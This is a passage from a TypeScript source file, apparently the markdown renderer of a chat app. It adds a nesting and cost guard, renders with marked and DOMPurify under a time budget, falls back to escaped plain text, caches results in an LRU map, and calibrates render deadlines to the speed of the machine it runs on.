    if (e instanceof RangeError) return "time";
    throw e;
  }
}

/** the render's deadline, at every 64th line the guard scans */
let lineRuns = 0;
function lineTick(): void {
  if (deadline !== null && (++lineRuns & 63) === 0) checkBudget();
}

function riskOf(source: string, limits: typeof MD_LIMITS): string | null {
  // marked's own first step: a lone `\r` ends a line there too
  const text = source.replace(/\r\n|\r/g, "\n");
  // nesting costs the block pass itself: checked on every line first (code
  // lines too: which lines are code is the block pass's to say), so the
  // pass below never meets a depth that overflows its stack or re-lexes
  // the text once per level
  let start = 0;
  let above = 0;
  let nested = 0;
  while (start <= text.length) {
    lineTick();
    let end = text.indexOf("\n", start);
    if (end < 0) end = text.length;
    const line = text.slice(start, end);
    start = end + 1;
    if (BLANK.test(line)) {
      above = 0;
      continue;
    }
    const { markers, lists, cols, end: prefix, tabs } = containerPrefix(line, limits.containerDepth);
    if (markers > limits.containerDepth) return "depth";
    above = nestingOf(markers, cols, above);
    nested +=
      above * (NEST_W.line + line.length + 3 * tabs) +
      prefix * (NEST_W.list * lists + NEST_W.quote * (markers - lists));
    if (nested > limits.nestWork) return "depth";
  }
  // the whole text as one unit is a quick upper bound (it counts a list's
  // items or a quote's lines as one paragraph, and code as text); with a
  // fence to leave out, or over a limit, marked's own units decide
  const wide = /[\u0100-\uffff]/.test(text);
  if (!FENCE_LEAD.test(text) && !inlineRisk([text], limits, wide)) return null;
  let units: string[];
  try {
    units = inlineUnits(text);
  } catch {
    return "blocks";
  }
  return inlineRisk(units, limits, wide);
}

/** The fallback: the text as it is, escaped, line breaks kept. */
export function plainHtml(text: string): string {
  return `<div class="md-plain">${esc(text)}</div>`;
}

/** marked + DOMPurify, or null when either threw (a stack overflow in
 *  marked's recursive tokenizers, BLOCK_DEPTH and the time budget are
 *  RangeErrors). */
function renderSafe(text: string): string | null {
  try {
    const { html: raw, blocks } = renderRaw(text);
    // DOMPurify's parse of it runs unchecked: not when the time is up already
    checkBudget();
    // a fragment, not a string: the code blocks go in as DOM nodes and the
    // whole tree is serialized once (no extra serialize → parse round)
    const frag: DocumentFragment | null = sanitizer().sanitize(raw, { ...PURIFY_CFG, RETURN_DOM_FRAGMENT: true });
    if (!frag) return "";
    // text inside deeply nested inline elements: see "Size"
    if (inlineDepth(frag as unknown as { firstElementChild: ElUp | null }) > INLINE_DEPTH) {
      throw new RangeError(`markdown: inline elements nested past ${INLINE_DEPTH}`);
    }
    fillCodeBlocks(frag, blocks);
    const box = frag.ownerDocument.createElement("div");
    box.append(frag);
    return box.innerHTML;
  } catch (e) {
    console.warn("markdown render failed, showing plain text", e);
    return null;
  }
}

// LRU: Map keeps insertion order, so a hit is moved to the end (delete +
// re-insert) and eviction drops the first (least recently used) key.
const CACHE_MAX = 400;
const cache = new Map<string, string>();
/** keys whose plain result came from reaching the deadline once: the next
 *  draw tries them again (a GC pause, a busy moment), a second miss stays */
const retryOnce = new Set<string>();

/** Markdown → sanitized HTML (memoized). Never throws: text marked can't
 *  handle safely comes back escaped, as plain text. */
export function renderMarkdown(text: string): string {
  return draw(text, false) ?? plainHtml(text);
}

/** renderMarkdown for an answer still streaming: null when the render
 *  reached its deadline (nothing is cached, no retry is planned), so the
 *  caller keeps the markdown it showed rather than turning the whole answer
 *  plain for a frame (a GC pause) or for the rest of the stream (a slow
 *  machine). Only the finished answer's render falls back to plain. */
export function renderMarkdownLive(text: string): string | null {
  return draw(text, true);
}

function draw(text: string, live: boolean): string | null {
  planCalibration();
  // the code controls' labels are localized — cache per language
  const key = `${currentLang()}\u0000${text}`;
  const hit = cache.get(key);
  const again = retryOnce.has(key);
  if (hit !== undefined && !again) {
    cache.delete(key);
    cache.set(key, hit);
    return hit;
  }
  // one budget for all of it: the guard, marked, DOMPurify, the code blocks
  overran = false;
  const rendered = withBudget(() => (markdownRisk(text) ? null : renderSafe(text)), renderBudget(text.length));
  if (overran && live) return null;
  retryOnce.delete(key);
  if (overran && !again) retryOnce.add(key);
  const html = rendered ?? plainHtml(text);
  cache.delete(key);
  cache.set(key, html);
  while (cache.size > CACHE_MAX) {
    const oldest = cache.keys().next().value;
    if (oldest === undefined) break;
    cache.delete(oldest);
    retryOnce.delete(oldest);
  }
  return html;
}

/** The reference text the machine is timed on (~16 KB): an ordinary
 *  answer's costliest shapes (a dense table, a 4-deep list), then sections
 *  of headings, prose, quotes and code. */
export function calibrationText(): string {
  const rows = Array.from({ length: 120 }, (_, k) => `| ${k} | ${k % 4 ? "v" : "**v**"} | \`x_${k}\` |`).join("\n");
  const list = Array.from({ length: 50 }, (_, k) => `- item ${k} \`c\`\n  - sub ${k}\n    - subsub [l](https://a.b/${k})\n      - leaf *${k}*`).join("\n");
  const sections = Array.from(
    { length: 30 },
    (_, k) =>
      `## ${k}. Step\n\nThis explains **why** the _parser_ changed, with a [link](https://example.com/${k}) and \`code\`.\n\n> a quote\n> > nested\n\n\`\`\`ts\nconst x${k} = await call(a, { c: [${k}] });\n\`\`\``,
  ).join("\n\n");
  return `| a | b | c |\n|---|---|---|\n${rows}\n\n${list}\n\n${sections}\n`;
}
/** what one render of calibrationText() takes on the dev Mac (M3 Pro,
 *  macOS 26, WKWebView, warm), ms, as timeReference measures it */
export const CALIBRATION_MS = 7;
/** the scale for a machine that renders calibrationText() in `ms` */
export function scaleFor(ms: number): number {
  return Math.min(MAX_SCALE, Math.max(1, ms / CALIBRATION_MS));
}
/** One render of the reference text, ms (it needs a DOM: DOMPurify): the
 *  mean of as many as fit in 25 ms, as WebKit's clock steps by 1 ms. */
export function timeReference(): number {
  const text = calibrationText();
  const t0 = performance.now();
  let t = t0;
  let n = 0;
  do {
    withBudget(() => (markdownRisk(text) ? null : renderSafe(text)), Infinity);
    n++;
    t = performance.now();
  } while (t - t0 < 25);
  return (t - t0) / n;
}
/** the machine's best timeReference so far, ms */
let bestReference = Infinity;
/** Takes the best of `runs` (timeReference) into the machine's scale and
 *  returns the scale. Only ever the best: a run slowed by a cold JIT or a
 *  busy moment doesn't raise it. */
export function calibrate(runs: number[]): number {
  bestReference = Math.min(bestReference, ...runs);
  machineScale = scaleFor(bestReference);
  return machineScale;
}
let calibrationPlanned = false;
/** After the app's first render, times the machine in three rounds (2 s,
 *  30 s and 2 min in: the JIT is warmer each time) of three runs, 300 ms
 *  apart, each blocking the UI thread ~25 ms. */
function planCalibration(): void {
  if (calibrationPlanned || typeof window === "undefined" || typeof document === "undefined") return;
  calibrationPlanned = true;
  const round = (left: number) => {
    if (left > 0) {
      calibrate([timeReference()]);
      setTimeout(() => round(left - 1), 300);
    }
  };
  for (const at of [2_000, 30_000, 120_000]) setTimeout(() => round(3), at);
}

/** Forget one text's rendering. A streamed answer is rendered again and again
 *  as it grows; the caller drops each superseded intermediate so those don't
 *  push the persisted messages out of the cache. */
export function dropMarkdownCache(text: string): void {
  const key = `${currentLang()}\u0000${text}`;
  cache.delete(key);
  retryOnce.delete(key);
}
